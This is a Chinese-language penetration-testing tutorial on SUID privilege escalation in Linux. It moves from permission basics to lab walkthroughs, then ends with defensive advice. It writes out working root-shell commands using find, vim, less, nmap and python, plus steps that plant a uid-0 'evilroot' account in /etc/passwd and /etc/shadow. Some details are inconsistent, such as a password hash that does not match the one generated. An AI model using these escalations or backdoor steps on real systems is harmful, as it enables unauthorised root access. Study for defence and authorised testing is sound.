# **· SUID**

## 什么是 SUID

> SUID 全称 **Set User ID**，是一种特殊的文件权限设置。当一个**可执行程序**被设置了 SUID 位后，**任何用户在执行该程序时，都将以该程序文件的所有者（通常是 root）的身份来运行**，而不是以当前用户的身份。

## 如何识别 SUID 文件

> 查看权限位：如果所有者权限的**执行位**（x）被替换为 **s**（小写s或大写S），则表示该文件拥有 SUID 权限。

- `-rwsr-xr-x`： 表示文件拥有 SUID 权限，**并且**所有者有执行权限（x）。这是正常可用的SUID。
- `-rwSr--r--`： 表示文件设置了 SUID 位，但**所有者没有执行权限（x）**。这是一个无效的设置（大写S）。

![1769255679628](images/1769255679628.png)

![1769256681818](images/1769256681818.png)

```bash
[root@wa ~]# ll -i 1.txt
67214417 -rw-r--r--. 1 root root 11 7月  19 16:19 1.txt

#属性解释
67214417   #inode号：系统中文件存储在磁盘中的唯一标识；类似座位号；
-  #代表是普通文件（d：目录  -：普通文件）
rw-r--r--.   #【rw-】：属主的权限，【r--】：属组的权限 ，【r--】：普通用户其他
1      #文件的硬链接数量
root   #属主
root   #属组
11     #字节大小1字节=8bit
       #1024字节=1kb
       #1024kb=1m
       #1024m=1g
       #1024g=1t
       #1024t=1p
       #1024p=1e
       
7月  19 16:19   #时间
1.txt  #文件名称

###查看文件更更更详细信息
[root@wa ~]# stat 1.txt 
  文件："1.txt"
  大小：11        	块：8          IO 块：4096   普通文件
设备：803h/2051d	Inode：67214417    硬链接：1
权限：(0644/-rw-r--r--)  Uid：(    0/    root)   Gid：(    0/    root)
最近访问：2024-07-19 16:19:00.106720775 +0800    #最近查看
最近更改：2024-07-19 16:19:00.106720775 +0800    #最近一次内容被修改的时间；
最近改动：2024-07-19 16:19:00.107720789 +0800    #属性信息发生变化的时间；
创建时间：-
```

## 查找所有 SUID 文件`在渗透测试中至关重要`

> 具有root权限，可执行命令

```bash
# 标准查找命令
find / -type f -perm -4000 2>/dev/null
```

![1769256309715](images/1769256309715.png)

```bash
# 更详细的查找命令
find / -type f -perm -u=s 2>/dev/null
```

![1769256351076](images/1769256351076.png)

```bash
# 同时查找SUID和GUID
find / -type f \( -perm -4000 -o -perm -2000 \) 2>/dev/null
```

![1769256373165](images/1769256373165.png)

## 为什么需要 SUID

> SUID 的设计初衷是**为了方便普通用户执行某些需要高权限的操作**，而不必赋予他们完全的 root 密码或 sudo 权限。

- **经典例子**：`/usr/bin/passwd`
  - 普通用户需要修改自己的密码，但密码文件 `/etc/shadow` 只有 root 可写。
  - `passwd` 程序被设置了 SUID 位，且所有者是 root。
  - 当用户执行 `passwd` 时，进程临时获得 root 权限，从而可以修改 `/etc/shadow` 文件，修改完成后权限恢复。

> 漏洞如何产生？

`漏洞产生的根源在于`：**如果一个 SUID 程序本身存在安全缺陷（如：命令注入、缓冲区溢出、逻辑缺陷），或者其行为可以被用户恶意引导，那么攻击者就可以利用该程序来执行任意命令，而这些命令将以 root 权限运行。**

`核心思想`找到具有SUID权限的、功能强大或存在缺陷的程序，使它以 root 身份执行我们想要的操作。

---

# **· 漏洞利用**

## 第一步：信息收集

> 在获得一个低权限 shell 后，第一件事就是枚举系统上的 SUID 文件。
>
> ```bash
> find / -type f -perm -4000 2>/dev/null | grep -v "/snap/" | grep -v "/proc/"
> ```

```bash
test01@jarway:/usr/bin$ find / -type f -perm -4000 2>/dev/null | grep -v "/snap/" | grep -v "/proc/"
/usr/bin/kismet_cap_ubertooth_one
/usr/bin/gpasswd
/usr/bin/ntfs-3g
/usr/bin/umount
/usr/bin/su
/usr/bin/kismet_cap_nrf_51822
/usr/bin/fusermount3
/usr/bin/kismet_cap_ti_cc_2531
/usr/bin/rsh-redone-rsh
/usr/bin/newgrp
/usr/bin/mount
/usr/bin/kismet_cap_nrf_52840
/usr/bin/kismet_cap_linux_wifi
/usr/bin/kismet_cap_hak5_wifi_coconut
/usr/bin/chsh
/usr/bin/vmware-user-suid-wrapper
/usr/bin/pkexec
/usr/bin/chfn
/usr/bin/kismet_cap_nxp_kw41z
/usr/bin/rsh-redone-rlogin
/usr/bin/kismet_cap_linux_bluetooth
/usr/bin/kismet_cap_ti_cc_2540
/usr/bin/sudo
/usr/bin/kismet_cap_nrf_mousejack
/usr/bin/kismet_cap_rz_killerbee
/usr/bin/passwd
/usr/sbin/pppd
/usr/sbin/mount.cifs
/usr/sbin/mount.nfs
/usr/lib/polkit-1/polkit-agent-helper-1
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/xorg/Xorg.wrap
/usr/lib/chromium/chrome-sandbox
/usr/lib/openssh/ssh-keysign
```

## 第二步：分析目标程序

> 对于找到的可疑 SUID 程序，需要分析：

1. **它属于谁？** `ls -la /path/to/binary`
2. **它有什么功能？** 查看 `man` 手册或运行 `binary --help`。
3. **它是否允许执行外部命令或读写文件？** 例如，是否有 `-exec`、`-c`、`!`（Vim）、`system()` 调用等参数。
4. **是否有已知的公开漏洞？** 搜索 `Exploit-DB`、`GitHub`。

## 第三步：经典案例与利用命令

> 当前用户信息
>
> ```bash
> ┌──(vulnuser㉿jarway)-[/root]
> └─$ sudo -l                                                                
> Matching Defaults entries for vulnuser on jarway:
>     env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty
> User vulnuser may run the following commands on jarway:
>     (ALL) NOPASSWD: /usr/bin/find
>     (ALL) NOPASSWD: /usr/bin/vim
>     (ALL) NOPASSWD: /usr/bin/nano
>     (ALL) NOPASSWD: /usr/bin/less
>     (root) NOPASSWD: /usr/bin/python*
> ```

### 案例 1: `find` - 最常用、最可靠

> `find` 命令有一个 `-exec` 参数，可以直接执行命令。
>
> `-p` 参数用于 bash，目的是在特权模式下保留当前的特权级别。

```bash
# 方法1：直接获取root shell
find / -name dummy -exec /bin/bash -p \;
# ===============================================
┌──(vulnuser㉿jarway)-[/root]
└─$ find / -name dummy -exec /bin/bash -p \;                                                     
bash-5.2# whoami
root
bash-5.2# 
```

![1769260623729](images/1769260623729.png)

### 案例 2: `vim` / `vimdiff` / `view`

> Vim 可以在编辑器中执行系统命令。

```bash
# 启动vim
vim /tmp/test
```

![1769261208499](images/1769261208499.png)

```bash
# 在vim命令行模式中输入
:set shell=/bin/bash
:shell
```

### 案例 3: `bash` (特定版本)

> 旧版本的 bash（<4.2-048）存在一个特性，可以通过 `-p` 参数在 SUID 环境下开启特权 shell。

```bash
bash -p
```

### 案例 4: `less` / `more`

> 分页程序，在浏览文件时可以通过 `!` 进入 shell。

```bash
less /etc/passwd
# 进入less后输入
!bash -p
```

### 案例 5: `nmap` (旧版本，交互模式)

> 旧版 nmap（5.x 之前）有一个交互模式，可以执行命令。

```bash
nmap --interactive
nmap> !bash
```

> 也可以使用 `nmap` 的脚本引擎

```bash
echo "os.execute('/bin/bash -p')" > /tmp/shell.nse
nmap --script=/tmp/shell.nse
```

### 案例 6: `cp` / `mv` / `cat` - 覆盖敏感文件

> 如果这些命令以 SUID root 运行，我们可以覆盖如 `/etc/passwd` 或 `/etc/shadow` 文件来添加 root 用户。

```bash
# 1. 生成一个密码为`toor`的root用户（openssl需要可用）
openssl passwd -1 -salt evil toor
# 得到哈希：$1$evil$wv0rl/gk6N9QTkfBH6vBZ.

```

![1769262737319](images/1769262737319.png)

```bash
# 2. 创建一个包含新root用户的passwd行和shadow行
echo "evilroot:x:0:0:root:/root:/bin/bash" > /tmp/fakepasswd
echo "evilroot:$1$evil$8RY71HtvoVTb85AtQ7iCv1:18987:0:99999:7:::" > /tmp/fakeshadow
```

![1769264490907](images/1769264490907.png)

```bash
# 3. 使用SUID的cat或cp将其追加到/etc/passwd
cat /tmp/fakepasswd >> /etc/passwd
cat /tmp/fakeshadow >> /etc/shadow
# 或者如果cp有SUID
cp /tmp/fakepasswd /etc/passwd
cp /tmp/fakeshadow /etc/shadow
```

![1769264538944](images/1769264538944.png)

![1769264571875](images/1769264571875.png)

![1769264592447](images/1769264592447.png)

```bash
# 4. 切换到evilroot用户
su evilroot
密码：toor
```

### 案例 7: `python` / `perl` / `ruby` 等解释器

> 如果这些解释器本身有 SUID 位，可以直接执行命令。

```bash
python -c 'import os; os.system("/bin/bash -p")'
perl -e 'exec "/bin/bash -p";'
```

---

# **· 防御措施**

> 了解攻击是为了更好的防御。系统管理员应：

1. **最小权限原则**：严格审查系统中的 SUID 文件，移除不必要的 SUID 位。

   ```bash
   chmod u-s /path/to/binary # 移除SUID位
   ```

2. **定期审计**：使用上述 `find` 命令定期检查新出现的 SUID 文件。

3. **更新与补丁**：保持系统和所有软件为最新版本，修复已知漏洞。

4. **使用更安全的替代品**：例如，用 `sudo` 来精细化控制权限，而非滥用 SUID。

5. **应用沙箱/容器**：在可能的情况下，将服务运行在容器或沙箱环境中，限制其影响范围。

> 手动查找和测试很繁琐，可以利用自动化工具：

- **LinEnum**：经典的 Linux 枚举脚本，会高亮显示有风险的 SUID 文件。

  ```bash
  git clone https://github.com/rebootuser/LinEnum.git
  ```

- **LinPEAS**：功能更强大的枚举脚本（推荐），能自动识别易受攻击的 SUID 程序并提供利用建议。

- **SUID3NUM**：专门针对 SUID/GUID 进行枚举和检查的工具。

- **GTFOBins**：**最重要的参考网站**。这是一个列表，详细列出了哪些 Unix 二进制文件可以在特定条件下（SUID、Sudo等）被用于权限提升。如果找到一个不熟悉的 SUID 程序，第一时间去 [GTFOBins](https://gtfobins.github.io/) 搜索。

